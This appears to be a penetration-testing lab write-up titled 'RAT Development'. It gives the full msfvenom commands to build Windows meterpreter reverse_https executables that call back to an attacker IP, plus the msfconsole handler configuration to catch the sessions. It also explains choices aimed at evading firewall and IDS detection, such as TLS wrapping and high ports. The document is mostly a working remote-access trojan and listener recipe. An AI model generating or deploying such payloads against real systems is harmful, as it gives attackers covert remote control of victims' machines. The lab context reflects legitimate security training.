## Phase 0: RAT Development

### Payload Generation

```bash
msfvenom -p windows/x64/meterpreter/reverse_https LHOST=10.0.17.43 LPORT=12443 -f exe -o rat1.exe
```

```bash
msfvenom -p windows/x64/meterpreter/reverse_https LHOST=10.0.17.43 LPORT=12444 -f exe -o rat2.exe
```

The `windows/x64/meterpreter/reverse_https` payload was selected because it wraps all C2 communications in TLS, making the traffic visually indistinguishable from legitimate HTTPS on a firewall or IDS. Ports 12443 and 12444 were chosen to satisfy the lab requirement of no port below 12000 while mimicking a high ephemeral port range that is less likely to trigger alerting rules. The `-f exe` flag produces a native Windows executable and `-o` writes the output directly to a named file for clean deployment.

### Listener Configuration

```bash
msfconsole
use exploit/multi/handler
set payload windows/x64/meterpreter/reverse_https
set LHOST 10.0.17.43
set LPORT 12443
run
```

`set payload windows/x64/meterpreter/reverse_https` was set to match the payload architecture baked into rat1.exe at generation time. `set LHOST 10.0.17.43` was set to the Kali IP so the handler binds to the correct interface to receive the callback. `set LPORT 12443` was set to match the port embedded in rat1.exe exactly, as a mismatch on either value will cause the session to fail to open. Only one listener is required since rat2.exe serves as an alternate payload and is not deployed in this exercise.